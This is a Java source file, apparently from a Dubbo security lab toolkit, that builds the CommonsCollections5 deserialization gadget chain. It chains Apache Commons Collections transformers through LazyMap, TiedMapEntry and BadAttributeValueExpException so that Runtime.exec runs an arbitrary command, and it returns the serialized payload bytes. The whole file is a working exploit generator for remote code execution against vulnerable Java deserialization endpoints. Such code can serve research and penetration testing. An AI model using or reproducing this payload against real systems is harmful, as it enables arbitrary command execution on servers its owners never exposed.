package org.dubbo.sec.lab.common.payload;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

/**
 * CC5: BadAttributeValueExpException -> TiedMapEntry -> LazyMap -> ChainedTransformer
 * Works on JDK 8u65+ (unlike CC1 which breaks on 8u71+).
 */
public class CommonsCollections5 implements GadgetChain {

    @Override
    public byte[] getPayload(String command) throws Exception {
        Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime", new Class[0]}),
            new InvokerTransformer("invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new Object[0]}),
            new InvokerTransformer("exec",
                new Class[]{String.class},
                new Object[]{command})
        };
        Transformer chain = new ChainedTransformer(transformers);

        Map innerMap = new HashMap();
        Map lazyMap = LazyMap.decorate(innerMap, chain);
        TiedMapEntry entry = new TiedMapEntry(lazyMap, "dummy");

        BadAttributeValueExpException obj = new BadAttributeValueExpException(null);
        Field valField = obj.getClass().getDeclaredField("val");
        valField.setAccessible(true);
        valField.set(obj, entry);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(obj);
        oos.close();
        return baos.toByteArray();
    }

    @Override
    public String getName() { return "CommonsCollections5"; }

    @Override
    public boolean isAvailable() {
        try {
            Class.forName("org.apache.commons.collections.functors.InvokerTransformer");
            Class.forName("org.apache.commons.collections.keyvalue.TiedMapEntry");
            Class.forName("javax.management.BadAttributeValueExpException");
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}
